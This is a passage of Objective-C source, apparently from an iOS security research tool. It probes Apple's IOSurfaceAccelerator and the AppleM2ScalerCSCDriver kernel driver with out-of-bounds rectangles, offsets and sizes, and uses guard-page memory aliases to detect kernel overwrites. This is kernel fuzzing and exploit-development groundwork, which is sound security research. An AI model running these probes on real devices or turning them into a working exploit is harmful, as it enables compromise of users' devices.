                    IOSurfaceRef w10TileSurf = IOSurfaceCreate((__bridge CFDictionaryRef)w10TileOobProps);
                    if (w10TileSurf) {
                        w10TileSz = IOSurfaceGetAllocSize(w10TileSurf);
                        w10TilePl = IOSurfaceGetPlaneCount(w10TileSurf);
                        if (tileDst && fTransfer) {
                            @try { w10TileOobKr = fTransfer(accel, w10TileSurf, tileDst, NULL, NULL, NULL, NULL); }
                            @catch (NSException *ex) { (void)ex; w10TileOobKr = (kern_return_t)0xe00002bc; }
                        }
                        if (tileDst && fTransform) {
                            @try { w10TrKr = fTransform(accel, w10TileSurf, tileDst, NULL, NULL, NULL, NULL, NULL); }
                            @catch (NSException *ex) { (void)ex; w10TrKr = (kern_return_t)0xe00002bc; }
                        }
                        CFRelease(w10TileSurf);
                    }

                    NSDictionary *htpcMetaProps = @{
                        (__bridge NSString *)kIOSurfaceWidth: @64,
                        (__bridge NSString *)kIOSurfaceHeight: @64,
                        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                        (__bridge NSString *)kIOSurfaceAllocSize: @16384,
                        @"IOSurfacePlaneInfo": @[
                            @{
                                @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64,
                                @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096,
                                @"IOSurfacePlaneCompressedTileDataOffset": @4096,
                                @"IOSurfacePlaneCompressedTileDataSize": @4096,
                                @"IOSurfacePlaneCompressedTileHeaderSize": @16384
                            },
                            @{
                                @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32,
                                @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @8192, @"IOSurfacePlaneSize": @2048
                            }
                        ]
                    };
                    IOSurfaceRef htpcMetaSurf = IOSurfaceCreate((__bridge CFDictionaryRef)htpcMetaProps);
                    if (htpcMetaSurf && tileDst && fTransfer) {
                        @try { htpcMetaKr = fTransfer(accel, htpcMetaSurf, tileDst, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; htpcMetaKr = (kern_return_t)0xe00002bc; }
                    } else if (!htpcMetaSurf) {
                        htpcMetaKr = (kern_return_t)0xe00002bd;
                    }
                    if (htpcMetaSurf) CFRelease(htpcMetaSurf);

                    // Negative/OOB yOffset + Transform + Filter/CustomFilter + bounded SourceRect/DestRect + zero/16B TransformSurfaceData
                    kern_return_t yNegKr = (kern_return_t)0xe00002c7, yBigKr = (kern_return_t)0xe00002c7, fltScaleKr = (kern_return_t)0xe00002c7;
                    kern_return_t rectNegKr = (kern_return_t)0xe00002c7, rectTrKr = (kern_return_t)0xe00002c7, rectSafeYKr = (kern_return_t)0xe00002c7, trZeroKr = (kern_return_t)0xe00002c7, trCommKr = (kern_return_t)0xe00002c7;
                    kern_return_t s1Sz0Kr = (kern_return_t)0xe00002c7, s1Sz16Kr = (kern_return_t)0xe00002c7, s1Sz512Kr = (kern_return_t)0xe00002c7;
                    uint8_t rectDstB0 = 0;
                    {
                        uint8_t s1Dummy[512] = {0};
                        s1Sz0Kr = io->callMethod(m2C5, 1, NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
                        s1Sz16Kr = io->callMethod(m2C5, 1, NULL, 0, s1Dummy, 16, NULL, NULL, NULL, NULL);
                        s1Sz512Kr = io->callMethod(m2C5, 1, NULL, 0, s1Dummy, 512, NULL, NULL, NULL, NULL);
                    }
                    if (tileDst && fTransfer) {
                        @try {
                            yNegKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)@{
                                isaKeyMap[@"BorderFillX"] ?: @"BorderFillX": @(-16),
                                isaKeyMap[@"BorderFillY"] ?: @"BorderFillY": @(-64)
                            }, NULL, NULL, NULL);
                        } @catch (NSException *ex) { (void)ex; yNegKr = (kern_return_t)0xe00002bc; }
                        @try {
                            yBigKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)@{
                                isaKeyMap[@"BorderFillX"] ?: @"BorderFillX": @0x7fffffff,
                                isaKeyMap[@"BorderFillY"] ?: @"BorderFillY": @0x7fffffff
                            }, NULL, NULL, NULL);
                        } @catch (NSException *ex) { (void)ex; yBigKr = (kern_return_t)0xe00002bc; }
                        @try {
                            NSString *srK = moreKeyMap[@"kIOSurfaceAcceleratorSourceRect"] ?: @"SourceRect";
                            NSString *drK = moreKeyMap[@"kIOSurfaceAcceleratorDestRect"] ?: @"DestRect";
                            NSDictionary *rectOpts = @{
                                srK: @{ @"X": @0, @"Y": @(-16), @"Width": @64, @"Height": @64 },
                                drK: @{ @"X": @0, @"Y": @0x7fffffff, @"Width": @64, @"Height": @64 }
                            };
                            rectNegKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)rectOpts, NULL, NULL, NULL);
                            if (IOSurfaceLock(tileDst, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                                void *tb = IOSurfaceGetBaseAddress(tileDst);
                                if (tb) rectDstB0 = ((const uint8_t *)tb)[0];
                                IOSurfaceUnlock(tileDst, kIOSurfaceLockReadOnly, NULL);
                            }
                            if (fTransform) {
                                rectTrKr = fTransform(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)rectOpts, NULL, NULL, NULL, NULL);
                            }
                            NSDictionary *safeYOpts = @{
                                srK: @{ @"X": @0, @"Y": @1, @"Width": @64, @"Height": @63 },
                                drK: @{ @"X": @0, @"Y": @1, @"Width": @64, @"Height": @63 }
                            };
                            rectSafeYKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)safeYOpts, NULL, NULL, NULL);
                        } @catch (NSException *ex) { (void)ex; rectNegKr = (kern_return_t)0xe00002bc; }
                        if (fTransform) {
                            @try {
                                trZeroKr = fTransform(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)@{
                                    @"TransformSurfaceData": [NSData data]
                                }, NULL, NULL, NULL, NULL);
                            } @catch (NSException *ex) { (void)ex; trZeroKr = (kern_return_t)0xe00002bc; }
                            @try {
                                uint32_t commHdr[4] = { 1, 16, 0, 0 };
                                trCommKr = fTransform(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)@{
                                    moreKeyMap[@"kIOSurfaceAcceleratorCommApi"] ?: @"CommApi": [NSData dataWithBytes:commHdr length:sizeof(commHdr)],
                                    @"TransformSurfaceData": [NSData dataWithBytes:commHdr length:sizeof(commHdr)]
                                }, NULL, NULL, NULL, NULL);
                            } @catch (NSException *ex) { (void)ex; trCommKr = (kern_return_t)0xe00002bc; }
                        }
                        vm_address_t fltBuf = 0;
                        if (vm_allocate(mach_task_self(), &fltBuf, 65536, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && fltBuf) {
                            int16_t *fb = (int16_t *)(uintptr_t)fltBuf;
                            for (size_t fi = 0; fi < 32768; fi++) fb[fi] = 0x100;
                            KPM2Filter32 fValid = { 0x8000U, 9U, 32U, 0x8000U, 15U, 32U, (uint64_t)fltBuf };
                            io->callMethod(m2C5, 4, NULL, 0, &fValid, sizeof(fValid), NULL, NULL, NULL, NULL);
                            @try {
                                NSMutableDictionary *fOpts = [NSMutableDictionary dictionary];
                                fOpts[@"Filter"] = @YES;
                                fOpts[@"CustomFilter"] = @YES;
                                if (isaKeyMap[@"Transform"]) fOpts[isaKeyMap[@"Transform"]] = @1;
                                fltScaleKr = fTransform ? fTransform(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)fOpts, NULL, NULL, NULL, NULL)
                                                        : fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)fOpts, NULL, NULL, NULL);
                            } @catch (NSException *ex) { (void)ex; fltScaleKr = (kern_return_t)0xe00002bc; }
                            vm_deallocate(mach_task_self(), fltBuf, 65536);
                        }
                    }
                    // 27.0->27.2 AppleM2ScalerCSCDriver 64-bit HistogramPixelBins (%d vs %ld) + async flush arena check
                    kern_return_t h64HiKr = (kern_return_t)0xe00002c7, h64NegKr = (kern_return_t)0xe00002c7, asyncFlushKr = (kern_return_t)0xe00002c7;
                    if (tileDst && fTransfer) {
                        @try {
                            uint64_t binsHi = 0x100000100ULL;
                            CFNumberRef hiNum = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &binsHi);
                            NSDictionary *h64Opts = @{
                                isaKeyMap[@"HistogramBinMode"] ?: @"HistogramBinMode": @1,
                                @"HistogramPixelBins": (__bridge id)hiNum ?: @(0x100000100ULL),
                                isaKeyMap[@"HistogramOffsetX"] ?: @"HistogramOffsetX": @0,
                                isaKeyMap[@"HistogramOffsetY"] ?: @"HistogramOffsetY": @0,
                                isaKeyMap[@"HistogramWidth"] ?: @"HistogramWidth": @32,
                                isaKeyMap[@"HistogramHeight"] ?: @"HistogramHeight": @32
                            };
                            h64HiKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)h64Opts, NULL, NULL, NULL);
                            if (hiNum) CFRelease(hiNum);
                        } @catch (NSException *ex) { (void)ex; h64HiKr = (kern_return_t)0xe00002bc; }
                        @try {
                            NSDictionary *hNegOpts = @{
                                isaKeyMap[@"HistogramBinMode"] ?: @"HistogramBinMode": @(-1),
                                @"HistogramPixelBins": @(-1),
                                isaKeyMap[@"HistogramOffsetX"] ?: @"HistogramOffsetX": @0,
                                isaKeyMap[@"HistogramOffsetY"] ?: @"HistogramOffsetY": @0,
                                isaKeyMap[@"HistogramWidth"] ?: @"HistogramWidth": @32,
                                isaKeyMap[@"HistogramHeight"] ?: @"HistogramHeight": @32
                            };
                            h64NegKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)hNegOpts, NULL, NULL, NULL);
                        } @catch (NSException *ex) { (void)ex; h64NegKr = (kern_return_t)0xe00002bc; }
                        @try {
                            asyncFlushKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)@{
                                isaKeyMap[@"SkipAsyncCallback"] ?: @"SkipAsyncCallback": @NO
                            }, NULL, NULL, NULL);
                        } @catch (NSException *ex) { (void)ex; asyncFlushKr = (kern_return_t)0xe00002bc; }
                    }
                    if (tileDst) CFRelease(tileDst);
                    [report appendFormat:@"  IOSA 27.3 tile/filter: w10=0x%x w10Oob=(sz=%zu,pl=%zu,xf=0x%x,tr=0x%x) htpcOob=(sz=%zu,pl=%zu,kr=0x%x,dst=0x%x[b0=0x%02x,b4k=0x%02x],tr=0x%x) htpcLrg=(kr=0x%x,b0=0x%02x,b4k=0x%02x,b32k=0x%02x,b40k=0x%02x) tileFmts=[%@] htpcMeta=0x%x yNeg=0x%x yBig=0x%x rectNeg=(0x%x,b0=0x%02x,tr=0x%x,safeY=0x%x) s1Sz=(0:0x%x,16:0x%x,512:0x%x) trZero=0x%x trComm=0x%x fltScale=0x%x h64=(hi=0x%x,neg=0x%x,afl=0x%x) moreKeys=[%@] allCstrs=[%@]\n",
                     (unsigned)w10Kr, w10TileSz, w10TilePl, (unsigned)w10TileOobKr, (unsigned)w10TrKr,
                     htpcOobAllocSz, htpcOobPlanes, (unsigned)htpcOobKr, (unsigned)htpcDstKr, htpcDstB0, htpcDstB4096, (unsigned)htpcTrDstKr,
                     (unsigned)htpcLrgKr, htpcLrgB0, htpcLrgB4k, htpcLrgB32k, htpcLrgB40k,
                     [tileFmtHits componentsJoinedByString:@","],
                     (unsigned)htpcMetaKr,
                     (unsigned)yNegKr, (unsigned)yBigKr, (unsigned)rectNegKr, rectDstB0, (unsigned)rectTrKr, (unsigned)rectSafeYKr,
                     (unsigned)s1Sz0Kr, (unsigned)s1Sz16Kr, (unsigned)s1Sz512Kr,
                     (unsigned)trZeroKr, (unsigned)trCommKr, (unsigned)fltScaleKr,
                     (unsigned)h64HiKr, (unsigned)h64NegKr, (unsigned)asyncFlushKr,
                     moreKeyHits.count ? [moreKeyHits componentsJoinedByString:@","] : @"none",
                     isaAllKeys.count ? [isaAllKeys componentsJoinedByString:@"|"] : @"none"];

                    // 27.3 AppleM2ScalerCSCDriver validateBufferRegions: sel[1] srcRect/dstRect (yOffset/xOffset) + compressed FourCC + HCU/Rect/Tile cstrings
                    NSMutableArray<NSString *> *s1RectHits = [NSMutableArray array];
                    {
                        vm_size_t pgSzR = vm_page_size ? vm_page_size : 16384;
                        vm_size_t backSz = pgSzR * 2;
                        vm_address_t rPtr = 0, rAlias = 0;
                        if (vm_allocate(mach_task_self(), &rPtr, backSz, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && rPtr) {
                            vm_prot_t rCur = 0, rMax = 0;
                            kern_return_t rRm = vm_remap(mach_task_self(), &rAlias, backSz, 0,
                                                         VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                                         mach_task_self(), rPtr, FALSE, &rCur, &rMax, VM_INHERIT_SHARE);
                            vm_protect(mach_task_self(), rPtr + pgSzR, pgSzR, FALSE, VM_PROT_NONE);
                            NSDictionary *r420Props = @{
                                (__bridge NSString *)kIOSurfaceWidth: @64,
                                (__bridge NSString *)kIOSurfaceHeight: @64,
                                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                                (__bridge NSString *)kIOSurfaceAllocSize: @(pgSzR),
                                @"IOSurfaceAddress": @((uint64_t)rPtr),
                                @"IOSurfacePlaneInfo": @[
                                    @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @4096 },
                                    @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @8192, @"IOSurfacePlaneSize": @2048 }
                                ]
                            };
                            IOSurfaceRef rDst = IOSurfaceCreate((__bridge CFDictionaryRef)r420Props);
                            IOSurfaceRef rSrc = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                                (__bridge NSString *)kIOSurfaceWidth: @64,
                                (__bridge NSString *)kIOSurfaceHeight: @64,
                                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                                @"IOSurfacePlaneInfo": @[
                                    @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096 },
                                    @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048 }
                                ]
                            });
                            if (rSrc && IOSurfaceLock(rSrc, 0, NULL) == KERN_SUCCESS) {
                                void *sb = IOSurfaceGetBaseAddress(rSrc);
                                size_t sSz = IOSurfaceGetAllocSize(rSrc);
                                if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                                IOSurfaceUnlock(rSrc, 0, NULL);
                            }
                            if (rDst && rSrc && rRm == KERN_SUCCESS && rAlias) {
                                uint32_t rSrcId = IOSurfaceGetID(rSrc);
                                uint32_t rDstId = IOSurfaceGetID(rDst);
                                struct KPRectCase { const char *tag; uint32_t sx, sy, sw, sh, dx, dy, dw, dh; };
                                static const struct KPRectCase rc[6] = {
                                    { "y0",    0,  0, 64, 64,  0,          0, 64, 64 },
                                    { "dy32",  0,  0, 64, 64,  0,         32, 64, 64 },
                                    { "dy192", 0,  0, 64, 64,  0,        192, 64, 64 },
                                    { "dyNeg", 0,  0, 64, 64,  0, 0xffffffff, 64, 64 },
                                    { "dx32",  0,  0, 64, 64, 32,          0, 64, 64 },
                                    { "sy32",  0, 32, 64, 64,  0,          0, 64, 64 }
                                };
                                for (size_t ri = 0; ri < 6; ri++) {
                                    memset((void *)rAlias, 0x11, backSz);
                                    uint8_t s1R[432] = {0};
                                    uint32_t *wR = (uint32_t *)s1R;
                                    wR[0] = rSrcId; wR[1] = rDstId;
                                    wR[0x40 / 4] = rc[ri].sx; wR[0x44 / 4] = rc[ri].sy;
                                    wR[0x48 / 4] = rc[ri].sw; wR[0x4c / 4] = rc[ri].sh;
                                    wR[0x60 / 4] = rc[ri].dx; wR[0x64 / 4] = rc[ri].dy;
                                    wR[0x68 / 4] = rc[ri].dw; wR[0x6c / 4] = rc[ri].dh;
                                    wR[0x70 / 4] = rc[ri].dw; wR[0x74 / 4] = rc[ri].dh;
                                    kern_return_t rk = io->callMethod(m2C5, 1, NULL, 0, s1R, sizeof(s1R), NULL, NULL, NULL, NULL);
                                    const uint8_t *ab = (const uint8_t *)rAlias;
                                    size_t lo = SIZE_MAX, hi = 0, nz = 0, ovr = 0;
                                    for (size_t bi = 0; bi < backSz; bi++) {
                                        if (ab[bi] != 0x11) {
                                            if (lo == SIZE_MAX) lo = bi;
                                            hi = bi;
                                            nz++;
                                            if (bi >= 10240) ovr++;
                                        }
                                    }
                                    [s1RectHits addObject:[NSString stringWithFormat:@"%s=0x%x(nz=%zu,lo=%zu,hi=%zu,ovr=%zu)",
                                                           rc[ri].tag, (unsigned)rk, nz, lo == SIZE_MAX ? 0 : lo, hi, ovr]];
                                }
                            }
                            if (rDst) CFRelease(rDst);
                            if (rSrc) CFRelease(rSrc);
                            if (rAlias) vm_deallocate(mach_task_self(), rAlias, backSz);
                            vm_deallocate(mach_task_self(), rPtr, backSz);
                        }
                    }

                    NSMutableArray<NSString *> *bgraRectHits = [NSMutableArray array];
                    {
                        vm_size_t pgSzB = vm_page_size ? vm_page_size : 16384;
                        vm_size_t backSzB = pgSzB * 2;
                        vm_address_t bPtr = 0, bAlias = 0;
                        if (vm_allocate(mach_task_self(), &bPtr, backSzB, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && bPtr) {
                            vm_prot_t bCur = 0, bMax = 0;
                            kern_return_t bRm = vm_remap(mach_task_self(), &bAlias, backSzB, 0,
                                                         VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                                         mach_task_self(), bPtr, FALSE, &bCur, &bMax, VM_INHERIT_SHARE);
                            vm_protect(mach_task_self(), bPtr + pgSzB, pgSzB, FALSE, VM_PROT_NONE);
                            IOSurfaceRef bDst = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                                (__bridge NSString *)kIOSurfaceWidth: @64,
                                (__bridge NSString *)kIOSurfaceHeight: @64,
                                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                                (__bridge NSString *)kIOSurfaceBytesPerRow: @256,
                                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA'),
                                (__bridge NSString *)kIOSurfaceAllocSize: @(pgSzB),
                                @"IOSurfaceAddress": @((uint64_t)bPtr)
                            });
                            if (bDst && bRm == KERN_SUCCESS && bAlias) {
                                uint32_t bDstId = IOSurfaceGetID(bDst);
                                struct KPBgraRect { const char *tag; uint32_t dy, dh; };
                                static const struct KPBgraRect brc[3] = {
                                    { "bg_dy32",  32, 64 },
                                    { "bg_dy64",  64, 64 },
                                    { "bg_dyNeg", 0xffffffff, 64 }
                                };
                                for (size_t bi = 0; bi < 3; bi++) {
                                    memset((void *)bAlias, 0x11, backSzB);
                                    uint8_t s1B[432] = {0};
                                    uint32_t *wB = (uint32_t *)s1B;
                                    wB[0] = liveSid; wB[1] = bDstId;
                                    wB[0x48 / 4] = 64; wB[0x4c / 4] = 64;
                                    wB[0x64 / 4] = brc[bi].dy;
                                    wB[0x68 / 4] = 64; wB[0x6c / 4] = brc[bi].dh;
                                    wB[0x70 / 4] = 64; wB[0x74 / 4] = brc[bi].dh;
                                    kern_return_t bk = io->callMethod(m2C5, 1, NULL, 0, s1B, sizeof(s1B), NULL, NULL, NULL, NULL);
                                    const uint8_t *ab = (const uint8_t *)bAlias;
                                    size_t nz = 0, ovr = 0;
                                    for (size_t off = 0; off < backSzB; off++) {
                                        if (ab[off] != 0x11) { nz++; if (off >= pgSzB) ovr++; }
                                    }
                                    [bgraRectHits addObject:[NSString stringWithFormat:@"%s=0x%x(nz=%zu,ovr=%zu)", brc[bi].tag, (unsigned)bk, nz, ovr]];
                                }
                            }
                            if (bDst) CFRelease(bDst);
                            if (bAlias) vm_deallocate(mach_task_self(), bAlias, backSzB);
                            vm_deallocate(mach_task_self(), bPtr, backSzB);
                        }
                    }

                    NSMutableArray<NSString *> *compFmtHits = [NSMutableArray array];
                    const uint32_t compFmts[] = {
                        '&v10', '&v08', '&x20', '&42v', '&42f', '&b42', '&f42',
                        'L008', 'L010', 'b32a', 'b64a', 'r408', 'v408', 'w30r',
                        'R10k', 'x422', 'v210', '420f', '422v', '2vuy'
                    };
                    for (size_t fi = 0; fi < sizeof(compFmts) / sizeof(compFmts[0]); fi++) {
                        uint32_t cf = compFmts[fi];
                        IOSurfaceRef cDst = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                            (__bridge NSString *)kIOSurfaceWidth: @64,
                            (__bridge NSString *)kIOSurfaceHeight: @64,
                            (__bridge NSString *)kIOSurfacePixelFormat: @(cf)
                        });
                        if (cDst) {
                            kern_return_t cKr = fTransfer ? fTransfer(accel, liveSurf, cDst, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;
                            if (cKr == KERN_SUCCESS || (cKr != (kern_return_t)0xe00002c7 && cKr != (kern_return_t)0xe00002c2)) {
                                [compFmtHits addObject:[NSString stringWithFormat:@"%c%c%c%c=0x%x(pl=%zu,sz=%zu)",
                                                        (char)(cf >> 24), (char)(cf >> 16), (char)(cf >> 8), (char)cf,
                                                        (unsigned)cKr, IOSurfaceGetPlaneCount(cDst), IOSurfaceGetAllocSize(cDst)]];
                            }
                            CFRelease(cDst);
                        }
                    }

                    // 27.3 AppleM2ScalerCSCDriver validateBufferRegions: tiled/planar offset near AllocSize + HCU/Interchange opts
                    NSMutableArray<NSString *> *tileOffHits = [NSMutableArray array];
                    {
                        IOSurfaceRef tileDst = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                            (__bridge NSString *)kIOSurfaceWidth: @64,
                            (__bridge NSString *)kIOSurfaceHeight: @64,
                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                            (__bridge NSString *)kIOSurfaceAllocSize: @16384,
                            @"IOSurfacePlaneInfo": @[
                                @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @12288, @"IOSurfacePlaneSize": @4096 },
                                @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @14336, @"IOSurfacePlaneSize": @2048 }
                            ]
                        });
                        if (tileDst && fTransfer) {
                            kern_return_t tOffKr = fTransfer(accel, liveSurf, tileDst, NULL, NULL, NULL, NULL);
                            kern_return_t tHcuKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)@{
                                @"IOSurfaceAcceleratorHCUApiVersion": @1,
                                @"Transform": @1
                            }, NULL, NULL, NULL);
                            [tileOffHits addObject:[NSString stringWithFormat:@"420edge=(0x%x,hcu=0x%x)", (unsigned)tOffKr, (unsigned)tHcuKr]];
                            CFRelease(tileDst);
                        }
                        IOSurfaceRef v08Dst = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                            (__bridge NSString *)kIOSurfaceWidth: @128,
                            (__bridge NSString *)kIOSurfaceHeight: @128,
                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'&v08'),
                            (__bridge NSString *)kIOSurfaceAllocSize: @32768
                        });
                        if (v08Dst && fTransfer) {
                            kern_return_t v08Kr = fTransfer(accel, liveSurf, v08Dst, (__bridge CFDictionaryRef)@{
                                @"IOSurfaceAcceleratorHCUApiVersion": @1,
                                @"HtpcLargeHeaders": @YES
                            }, NULL, NULL, NULL);
                            [tileOffHits addObject:[NSString stringWithFormat:@"v08=0x%x(pl=%zu,sz=%zu)",
                                                    (unsigned)v08Kr, IOSurfaceGetPlaneCount(v08Dst), IOSurfaceGetAllocSize(v08Dst)]];
                            CFRelease(v08Dst);
                        }
                    }

                    NSMutableArray<NSString *> *hcuCstrs = [NSMutableArray array];
                    if (isaDl.dli_fbase) {
                        unsigned long hSecSz = 0;
                        const uint8_t *hSecPtr = getsectiondata((const struct mach_header_64 *)isaDl.dli_fbase, "__TEXT", "__cstring", &hSecSz);
                        uint8_t hChk0 = 0;
                        if (hSecPtr && hSecSz > 0 && hSecSz < (1024 * 1024) && KPSafeReadU8((vm_address_t)hSecPtr, 0, &hChk0)) {
                            size_t hPos = 0;
                            vm_size_t hLastPg = (vm_size_t)-1;
                            while (hPos < hSecSz && hcuCstrs.count < 64) {
                                vm_size_t hCurPg = ((vm_address_t)hSecPtr + hPos) >> 14;
                                if (hCurPg != hLastPg) {
                                    uint8_t pk = 0;
                                    if (!KPSafeReadU8((vm_address_t)hSecPtr, hPos, &pk)) break;
                                    hLastPg = hCurPg;
                                }
                                const char *hs = (const char *)(hSecPtr + hPos);
                                size_t hlen = strnlen(hs, hSecSz - hPos);
                                if (hlen > 2 && hlen < 96 &&
                                    (strstr(hs, "HCU") != NULL || strstr(hs, "Interchange") != NULL ||
                                     strstr(hs, "Tile") != NULL || strstr(hs, "tile") != NULL ||
                                     strstr(hs, "HTPC") != NULL || strstr(hs, "Macro") != NULL)) {
                                    NSString *hns = [NSString stringWithUTF8String:hs];
                                    if (hns && ![hcuCstrs containsObject:hns]) [hcuCstrs addObject:hns];
                                }
                                hPos += hlen + 1;
                            }
                        }
                    }
                    [report appendFormat:@"  IOSA 27.3 rect/tileFmt: 420rect=[%@] bgraRect=[%@] compFmts=[%@] tileOff=[%@] hcuCstrs=[%@]\n",
                     s1RectHits.count ? [s1RectHits componentsJoinedByString:@","] : @"none",
                     bgraRectHits.count ? [bgraRectHits componentsJoinedByString:@","] : @"none",
                     compFmtHits.count ? [compFmtHits componentsJoinedByString:@","] : @"none",
                     tileOffHits.count ? [tileOffHits componentsJoinedByString:@","] : @"none",
                     hcuCstrs.count ? [hcuCstrs componentsJoinedByString:@"|"] : @"none"];
                }
                io->serviceClose(m2C5);
            }
            if (m2S5) io->objectRelease(m2S5);
        }
        if (accel) CFRelease(accel);
    } else {
        [report appendString:@"  IOSurfaceAccelerator: UNAVAILABLE\n"];
    }

    [KPLog.shared setBreadcrumb:@"iokit:applejpeg"];
    [KPLog.shared append:@"[iokit.selectors] start AppleJPEG + IOConnectAddClient"];
    // 3C) AppleJPEG.framework export availability check
    void *ajFw = dlopen("/System/Library/PrivateFrameworks/AppleJPEG.framework/AppleJPEG", RTLD_LAZY);
    if (ajFw) {
        const char *ajSyms[] = {
            "applejpeg_decode_create",
            "applejpeg_decode_open_mem",
            "applejpeg_decode_destroy",
            "applejpeg_encode_create",
            "applejpeg_encode_destroy",
            "applejpeg_resize_plugin_set_preferred_format"
        };
        NSMutableArray<NSString *> *ajPresent = [NSMutableArray array];
        for (size_t i = 0; i < sizeof(ajSyms) / sizeof(ajSyms[0]); i++) {
            if (dlsym(ajFw, ajSyms[i]) != NULL) {
                [ajPresent addObject:[NSString stringWithUTF8String:ajSyms[i]]];
            }
        }
        [report appendFormat:@"  AppleJPEG.framework: loaded=YES syms=[%@]\n", [ajPresent componentsJoinedByString:@","]];
        NSMutableArray<NSString *> *ajCStrings = [NSMutableArray array];
        void *ajCreateSym = dlsym(ajFw, "applejpeg_decode_create");
        Dl_info ajDl = {0};
        if (ajCreateSym && dladdr(ajCreateSym, &ajDl) && ajDl.dli_fbase) {
            unsigned long ajSecSz = 0;
            const uint8_t *ajSec = getsectiondata((const struct mach_header_64 *)ajDl.dli_fbase, "__TEXT", "__cstring", &ajSecSz);
            uint8_t ajChk = 0;
            if (ajSec && ajSecSz > 0 && ajSecSz < (1024 * 1024) && KPSafeReadU8((vm_address_t)ajSec, 0, &ajChk)) {
                size_t apos = 0;
                vm_size_t ajLastPg = (vm_size_t)-1;
                while (apos < ajSecSz && ajCStrings.count < 24) {
                    vm_size_t curPg = ((vm_address_t)ajSec + apos) >> 14;
                    if (curPg != ajLastPg) {
                        uint8_t pChk = 0;
                        if (!KPSafeReadU8((vm_address_t)ajSec, apos, &pChk)) break;
                        ajLastPg = curPg;
                    }
                    const char *s = (const char *)(ajSec + apos);
                    size_t slen = strnlen(s, ajSecSz - apos);
                    if (slen > 3 && slen < 96 &&
                        (strstr(s, "AppleJPEG") != NULL || strstr(s, "ajpeg") != NULL ||
                         strstr(s, "UserClient") != NULL || strstr(s, "boundary") != NULL ||
                         strstr(s, "IOSurface") != NULL)) {
                        NSString *ns = [NSString stringWithUTF8String:s];
                        if (ns && ![ajCStrings containsObject:ns]) [ajCStrings addObject:ns];
                    }
                    apos += slen + 1;
                }
            }
        }
        // Generate real valid baseline 64x64 JPEG via CoreGraphics + UIImageJPEGRepresentation (thread-safe)
        NSData *jpgData = nil;
        CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
        if (cs) {
            uint8_t *px = (uint8_t *)calloc(1, 64 * 64 * 4);
            if (px) {
                for (size_t i = 0; i < 64 * 64; i++) {
                    px[i * 4 + 0] = (uint8_t)(i & 0xff);
                    px[i * 4 + 1] = 0x80;
                    px[i * 4 + 2] = 0x40;
                    px[i * 4 + 3] = 0xff;
                }
                CGContextRef ctx = CGBitmapContextCreate(px, 64, 64, 8, 64 * 4, cs, kCGImageAlphaPremultipliedLast);
                if (ctx) {
                    CGImageRef imgRef = CGBitmapContextCreateImage(ctx);
                    if (imgRef) {
                        UIImage *srcUi = [UIImage imageWithCGImage:imgRef];
                        jpgData = UIImageJPEGRepresentation(srcUi, 0.85);
                        CGImageRelease(imgRef);
                    }
                    CGContextRelease(ctx);
                }
                free(px);
            }
            CGColorSpaceRelease(cs);
        }
